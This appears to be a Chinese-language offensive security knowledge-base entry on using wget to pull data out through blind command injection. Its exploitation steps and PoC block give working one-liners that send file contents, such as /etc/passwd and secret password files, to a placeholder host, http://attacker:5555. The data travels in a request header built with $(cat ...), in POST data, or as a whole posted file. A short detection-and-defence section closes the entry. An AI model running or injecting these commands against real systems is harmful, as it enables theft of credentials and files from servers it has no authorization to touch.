---
id: web-generic-command-injection-blind-exfil-wget
title: 盲命令注入用 wget 外带：--header="EVIL:$(cat file)" 请求头带内容（多行用 xargs echo -n），或 --post-data / --post-file 上传
type: scenario
domain: web
path: web/generic
technique: blind-command-injection-wget-exfil
tags:
- command-injection
- blind
- exfiltration
- wget
- http
- header
- post-file
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:26:46+08:00'
  notes: V1340 已对照原文全文与 17 张截图核对：--header="EVIL:$(cat file)"（图06）、xargs echo -n 压多行（图07）、--post-data exfil=$(cat ...)（图08）、--post-file trophy.php（图09）均与原文/截图一致（按 GNU wget 正确长选项写法）；已移除失效链接；原文未给受影响版本。未实机复现。
url: /docs/web/generic/web-generic-command-injection-blind-exfil-wget/
draft: false
kb_aliases:
- 盲注 wget 外带
- wget --header 命令替换外带
- wget --post-file 外带
- wget post-data 外带
---

## 一句话结论

盲命令注入拿不到回显时，若目标有 wget，可用 `wget --header="EVIL:$(cat /path/file)" http://attacker:port` 把文件内容塞进自定义请求头，从攻击者访问日志里读取；多行文件用 `cat file | xargs echo -n` 把换行压成空格；也可用 `wget --post-data exfil=$(cat file) http://attacker` 或 `wget --post-file {file} http://attacker` 以 POST 体上传。

## 原理

- wget 是常用于非交互下载的工具，但支持自定义请求头与 POST：`--header='name:value'` 添加任意请求头，`--post-data` 发送表单字符串，`--post-file` 把本地文件作为 POST body。
- 注入命令里用 `$()` 命令替换把 `cat file` 的输出展开进 `--header` 的 value（或 `--post-data` 的 value），wget 发出请求后，攻击者服务器的访问日志/抓包就记录了文件内容。
- 多行文本不能直接放进 HTTP 头：`cat /etc/passwd | xargs echo -n` 会把每行拼接成一行（换行变空格），从而能作为单个请求头值发送。
- `--post-file` 可把整个文件（如目标 PHP 源码）作为 POST 请求体发给攻击者，便于看源码确认漏洞或拿答案。

## 触发条件

- 存在盲 OS 命令注入，可执行命令替换 `$()` 或反引号，可执行管道。
- 目标有 wget，且能出网到攻击者 HTTP 服务器。
- 攻击者有可记录请求头/POST body 的 HTTP 服务（如 `python -m http.server` 的日志或自写 listener）。

## 利用步骤

1. 攻击者起 HTTP 服务并观察日志（如 `python server.py 5555`）。
2. 单行内容：注入 `wget --header="EVIL:$(cat /data/secret/password.txt)" http://attacker:5555`，在日志看 `EVIL:` 头。
3. 多行内容：注入 `wget --header="evil:$(cat /etc/passwd | xargs echo -n)" http://attacker:5555`。
4. POST 方式：`wget --post-data exfil=$(cat /data/secret/secretcode.txt) http://attacker:5555`，看 POST 体。
5. 传文件：`wget --post-file trophy.php http://attacker:5555`，POST body 即文件内容。

## PoC

```text
# 请求头带出单行内容
wget --header="EVIL:$(cat /data/secret/password.txt)" http://attacker:5555

# 多行内容压成一行（xargs echo -n）
wget --header="evil:$(cat /etc/passwd | xargs echo -n)" http://attacker:5555

# POST 表单带出
wget --post-data exfil=$(cat /data/secret/secretcode.txt) http://attacker:5555

# POST 整个文件
wget --post-file trophy.php http://attacker:5555
```

攻击者日志中可见请求头 `EVIL: <文件内容>` 或 POST body 中的 `exfil=<内容>`。

说明：仅用于授权测试；未对真实站点执行。

## 变体与关联

- 变体：`--header` 也可塞进多段 `$(...)`；`--body-file`/`--post-file` 可换任意敏感文件（源码、配置）；wget 默认 User-Agent 为 `Wget/x.y`，日志中易识别。
- 关联：[[web-generic-command-injection-blind-exfil-netcat]]。
- 边界：HTTP 头值不允许换行，多行必须压平或改用 POST；wget 不存在时换 curl 或 DNS/ICMP 通道。

## 检测与防御

- 检测：Web 进程派生 wget 子进程、出站到陌生 IP 的 HTTP 请求；请求头的值异常长或含系统文件特征；命令行含 `wget --header`、`--post-file`。
- 防御：参数化 API 禁止拼接 shell；出站 egress ACL；WAF 拦 `wget `、`$(cat`；最小化镜像移除 wget。
